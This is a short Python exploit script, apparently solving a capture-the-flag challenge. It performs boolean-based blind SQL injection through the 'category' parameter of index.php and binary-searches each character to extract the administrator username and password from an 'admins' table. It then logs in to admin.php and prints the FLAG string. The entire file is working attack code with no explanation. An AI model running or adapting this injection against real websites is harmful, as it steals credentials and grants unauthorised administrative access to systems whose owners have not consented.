import sys, re, urllib.request, urllib.parse, http.cookiejar
base = sys.argv[1].rstrip('/')

def true(cond):
    q = "Nature' AND " + cond + "-- -"
    body = urllib.request.urlopen(base + '/index.php?category=' + urllib.parse.quote(q)).read().decode()
    return 'does not  exist' not in body and 'Error in query' not in body

def extract(expr):
    out = ''
    for i in range(1, 100):
        lo, hi = 0, 127
        while lo < hi:
            mid = (lo + hi + 1) // 2
            if true(f'ascii(substr(({expr}),{i},1))>={mid}'):
                lo = mid
            else:
                hi = mid - 1
        if lo == 0:
            break
        out += chr(lo)
    return out

user = extract('select username from admins limit 1')
pw = extract('select password from admins limit 1')
op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
body = op.open(base + '/admin.php', urllib.parse.urlencode({'username': user, 'password': pw}).encode()).read().decode()
m = re.search(r'FLAG\{[^}]+\}', body)
print(m.group(0) if m else body); sys.exit(0 if m else 1)
